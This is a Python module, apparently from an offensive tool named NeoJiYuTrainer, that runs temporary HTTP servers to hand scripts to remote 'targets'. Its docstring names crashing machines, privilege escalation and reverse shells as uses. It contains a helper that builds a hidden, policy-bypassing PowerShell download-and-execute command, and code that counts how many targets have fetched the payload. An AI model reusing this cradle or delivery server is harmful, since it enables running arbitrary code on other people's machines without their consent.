# SPDX-License-Identifier: MIT
"""临时 HTTP 服务的共用生命周期。

蓝屏、提权、反弹终端与文件传送都需要一个只在本机运行几秒到几分钟的 HTTP
服务：绑定随机端口、后台线程响应、关闭时释放端口。差异只在“回什么内容”，
所以这里只抽公共部分，具体响应由子类或回调实现。
"""

import socket
import sys
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from threading import Event, RLock, Thread, Timer
from time import monotonic, sleep

from NeoJiYuTrainer.Shared.Logs import Runtime as runtime

__all__ = [
    "HostedHttpServer",
    "ScriptHttpServer",
    "get_hosted_server",
    "powershell_download_command",
    "wait_for_hosted_server",
]


def powershell_download_command(url):
    """生成让目标取回并执行托管脚本的单条 PowerShell 命令。

    Args:
        url: 脚本下载地址。

    Returns:
        str: 隐藏窗口运行 PowerShell 并立即执行脚本文本的命令。
    """
    return (
        "powershell -w hidden -ep Bypass -c "
        '"$c=[Net.WebClient]::new();$c.Proxy=$null;'
        "iex($c.DownloadString('%s'))\"" % url
    )


def get_hosted_server(registry, lock, match, factory):
    """返回注册表里仍在运行且匹配的服务，没有就新建并启动。

    旧服务保留到自身超时关闭，避免创建新服务时让上一批目标取不到脚本。

    Args:
        registry: 保存托管服务的列表。
        lock: 保护列表的锁。
        match: 接收候选服务并判断是否可复用的回调。
        factory: 新建服务的工厂，返回尚未启动的服务。

    Returns:
        HostedHttpServer: 可用的已启动服务。
    """
    with lock:
        registry[:] = [item for item in registry if not item.closed]
        # 遍历副本：命中的旧服务可能在续期时关闭并从列表移除，直接遍历
        # 原列表会跳过紧随其后的可复用服务。
        for item in list(registry):
            if match(item):
                touch = getattr(item, "touch", None)
                if touch is not None:
                    touch()
                # 续期期间定时器可能刚好把服务关闭，此时不能返回已关闭句柄。
                if getattr(item, "closed", False):
                    registry.remove(item)
                    continue
                # 复用的服务移到末尾，wait_for_hosted_server 才能等到实际被
                # 下发给目标的那一个，而不是恰好最后创建的旧服务。
                registry.remove(item)
                registry.append(item)
                return item
        server = factory()
        server.start()
        registry.append(server)
        return server


def wait_for_hosted_server(registry, lock, timeout, expected=1):
    """等待注册表里最近启动且仍在运行的服务被目标取走。

    Args:
        registry: 保存托管服务的列表。
        lock: 保护列表的锁。
        timeout: 最长等待秒数。
        expected: 需要取走脚本的不同目标数量。

    Returns:
        bool: 目标已取走脚本时为 True；没有可用服务或超时时为 False。
    """
    with lock:
        server = next((item for item in reversed(registry) if not item.closed), None)
    return server is not None and server.wait(timeout, expected)


class _HostingHTTPServer(ThreadingHTTPServer):
    """Windows 上与原生服务一致独占端口；其他系统沿用标准复用行为。"""

    allow_reuse_address = sys.platform != "win32"

    def server_bind(self):
        if self.allow_reuse_address is False and hasattr(socket, "SO_EXCLUSIVEADDRUSE"):
            self.socket.setsockopt(socket.SOL_SOCKET, socket.SO_EXCLUSIVEADDRUSE, 1)
        super().server_bind()


class _RequestHandler(BaseHTTPRequestHandler):
    """把请求转给 ``HostedHttpServer.handle``；访问日志不写标准错误。"""

    protocol_version = "HTTP/1.0"

    def do_GET(self):
        self.server.owner.handle(self)

    def log_message(self, *_args):
        """内部服务不需要访问日志，避免刷屏。"""


class HostedHttpServer:
    """监听随机端口的临时 HTTP 服务。

    Attributes:
        host: 目标回连用的本机地址；None 表示调用方只关心端口。
        path: 默认下载路径。
    """

    def __init__(self, bind_host="0.0.0.0", port=0, handler=None, ttl=None):
        """绑定端口，但不会启动响应线程。

        Args:
            bind_host: 监听地址。
            port: 端口，0 表示由系统分配。
            handler: 接收 ``BaseHTTPRequestHandler`` 的回调；省略时用
                :meth:`handle`。
            ttl: 多少秒后自动关闭；None 表示只由调用方关闭。
        """
        self.host = None
        self.path = "/"
        self._handler = handler
        self._ttl = ttl
        self._closed = False
        self._thread = None
        self._timer = None
        self._started = False
        self._lifecycle_lock = RLock()
        self._httpd = _HostingHTTPServer((bind_host, port), _RequestHandler)
        # BaseHTTPRequestHandler 通过 self.server.owner 找到真正的服务对象。
        self._httpd.owner = self
        self._httpd.daemon_threads = True
        runtime.debug(
            "网络",
            "临时 HTTP 服务已绑定",
            "地址：%s；端口：%d" % (bind_host, self.port),
        )

    @property
    def port(self):
        """返回实际监听的端口。"""
        return self._httpd.server_address[1]

    @property
    def closed(self):
        """服务是否已经关闭。"""
        return self._closed

    def url_for(self, host=None, path=None):
        """返回目标下载用的地址。"""
        return "http://%s:%d%s" % (
            host or self.host,
            self.port,
            path or self.path,
        )

    def start(self):
        """启动响应线程；重复调用无副作用。"""
        with self._lifecycle_lock:
            if self._closed:
                raise RuntimeError("HTTP 服务已关闭")
            if self._thread is not None:
                return self
            self._thread = Thread(
                target=self._httpd.serve_forever,
                kwargs={"poll_interval": 0.1},
                daemon=True,
            )
            self._thread.start()
            self._started = True
            runtime.debug(
                "网络",
                "临时 HTTP 服务已启动",
                "端口：%d；TTL：%s" % (self.port, self._ttl),
            )
            if self._ttl is not None:
                self._start_timer()
            return self

    def _start_timer(self):
        """启动或重启自动关闭定时器。"""
        if self._timer is not None:
            self._timer.cancel()
        timer = Timer(self._ttl, self.close)
        # 定时器也是线程，非守护的话界面退出会一直等它。
        timer.daemon = True
        timer.start()
        self._timer = timer

    def touch(self):
        """复用服务时续期 TTL；已关闭或无 TTL 时无副作用。"""
        with self._lifecycle_lock:
            if not self._closed and self._ttl is not None:
                self._start_timer()

    def handle(self, request):
        """把请求交给构造时传入的回调；没有回调时返回 404。"""
        if self._handler is None:
            request.send_error(404)
            return
        self._handler(request)

    def close(self):
        """停止监听并等线程退出，可重复调用。"""
        with self._lifecycle_lock:
            if self._closed:
                return
            self._closed = True
            if self._timer is not None:
                self._timer.cancel()
                self._timer = None
            if self._started:
                self._httpd.shutdown()
            self._httpd.server_close()
            if self._thread is not None:
                self._thread.join(1)
                if self._thread.is_alive():
                    runtime.warning(
                        "网络",
                        "临时 HTTP 服务线程未能及时退出",
                        "端口：%d" % self.port,
                    )
                self._thread = None
            runtime.debug("网络", "临时 HTTP 服务已关闭", "端口：%d" % self.port)


class ScriptHttpServer(HostedHttpServer):
    """托管同一份脚本文本，目标取走后置位 ``served``。

    ``path`` 非空时只响应完全匹配该路径（忽略查询串）的请求，空串才接受
    任意路径；Python 回退实现的匹配规则与原生服务一致。优先使用
    ``NeoJiYuTrainerNet`` 的原生脚本服务；旧版 DLL 没有该导出时退回 Python
    的 ``HostedHttpServer``。
    """

    def __init__(self, host, body, path, ttl=None):
        """初始化服务。

        Args:
            host: 目标回连用的本机地址。
            body: 脚本文本；内部按 UTF-8 编码。
            path: 写进下载地址的路径。
            ttl: 自动关闭秒数。
        """
        self.host = host
        self.path = path
        self.body = str(body).encode("utf-8")
        self.served = Event()
        self._served_ips = set()
        self._native = None
        self._port = 0
        self._closed = False
        self._started = False
        self._timer = None
        self._native_ttl = ttl
        self._lifecycle_lock = RLock()
        try:
            from NeoJiYuTrainer.System.Net import Native as native

            self._native = native.script_server_start("0.0.0.0", self.body, path)
        except (OSError, AttributeError) as error:
            runtime.debug(
                "网络", "原生脚本 HTTP 服务不可用，回退 Python 实现", str(error)
            )
            self._native = None
        else:
            if self._native is None:
                runtime.debug("网络", "原生脚本 HTTP 服务返回空句柄，回退 Python 实现")
        if self._native is not None:
            self._port = self._native.port
            return
        super().__init__(ttl=ttl)
        # 基类构造会重置 host/path，回退路径要再写回自己的值。
        self.host = host
        self.path = path

    @property
    def port(self):
        """返回实际监听端口。"""
        if self._port:
            return self._port
        return super().port

    @property
    def url(self):
        """返回目标下载脚本用的地址。"""
        return self.url_for()

    def start(self):
        """启动服务；原生路径在构造时已经开始监听。"""
        with self._lifecycle_lock:
            if self._closed:
                raise RuntimeError("HTTP 服务已关闭")
            if self._started:
                return self
            if self._native is not None:
                self._started = True
                if self._native_ttl is not None:
                    timer = Timer(self._native_ttl, self.close)
                    timer.daemon = True
                    timer.start()
                    self._timer = timer
                return self
        return super().start()

    def touch(self):
        """复用脚本服务时续期 TTL。"""
        with self._lifecycle_lock:
            if self._closed:
                return
            if self._native is None:
                super().touch()
                return
            if self._native_ttl is None:
                return
            if self._timer is not None:
                self._timer.cancel()
            timer = Timer(self._native_ttl, self.close)
            timer.daemon = True
            timer.start()
            self._timer = timer

    def handle(self, request):
        """校验请求路径后返回脚本文本并记一次“已被取走”。

        ``self.path`` 为空时任何路径都返回脚本，否则去掉查询串后必须与
        ``self.path`` 完全相等，不匹配返回 404。
        """
        request_path = request.path.split("?", 1)[0]
        if self.path and request_path != self.path:
            request.send_error(404)
            return
        # 固定局部引用：发送头和正文必须来自同一份快照，避免 set_body 竞态。
        with self._lifecycle_lock:
            body = self.body
        request.send_response(200)
        request.send_header("Content-Type", "text/plain; charset=utf-8")
        request.send_header("Content-Length", str(len(body)))
        request.send_header("Cache-Control", "no-store")
        request.end_headers()
        request.wfile.write(body)
        with self._lifecycle_lock:
            self._served_ips.add(request.client_address[0])
        self.served.set()

    def served_count(self):
        """返回已经取走脚本的不同客户端数量。"""
        with self._lifecycle_lock:
            native = self._native
            if native is not None:
                return native.served_count()
        return len(self._served_ips)

    def set_body(self, body):
        """更新脚本文本，供目标后续请求下载。"""
        data = str(body).encode("utf-8")
        with self._lifecycle_lock:
            self.body = data
            native = self._native
            if native is not None:
                native.set_body(data)

    def wait(self, timeout, expected=1):
        """等至少 ``expected`` 个不同目标取走脚本。"""
        if self._native is None and expected <= 1:
            # 回退服务由 ``handle`` 置位 ``served``；基类没有 wait 方法，
            # 不能调用 ``super().wait``。
            return self.served.wait(timeout)
        deadline = monotonic() + timeout
        while not self._closed:
            if self.served_count() >= expected:
                self.served.set()
                return True
            if monotonic() >= deadline:
                return False
            sleep(0.02)
        return self.served_count() >= expected

    def close(self):
        """停止监听并释放句柄，可重复调用。"""
        with self._lifecycle_lock:
            if self._closed:
                return
            if self._native is not None:
                # 原生路径没有基类的 HTTP 服务对象；基类 close 会先看 _closed
                # 直接返回，所以这里自己置位并释放。
                self._closed = True
                if self._timer is not None:
                    self._timer.cancel()
                    self._timer = None
                native = self._native
                self._native = None
                native.close()
                return
        # 回退路径交给基类关闭监听套接字；不能在调用前先把 _closed 置位，
        # 否则基类会直接返回，socket 不会被释放。
        super().close()
